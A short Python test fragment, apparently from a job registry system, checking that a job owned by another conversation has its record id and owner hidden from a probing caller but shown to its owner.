    scope(reg_c)
    reg = registry_for(reg_c)
    rid = reg.add(name="bench", place="workspace", lifetime="job", command="sleep 9", port=None,
                  owner="conversation:other", origin="owner", backend="jobs", backend_ref="job-abc123",
                  backend_token="", meta={})
    w = R._other_owner_wall("job-abc123", reg.get(rid), "probe")
    assert rid not in w and "conversation:other" not in w
    assert rid in R._other_owner_wall("job-abc123", reg.get(rid), "owner")
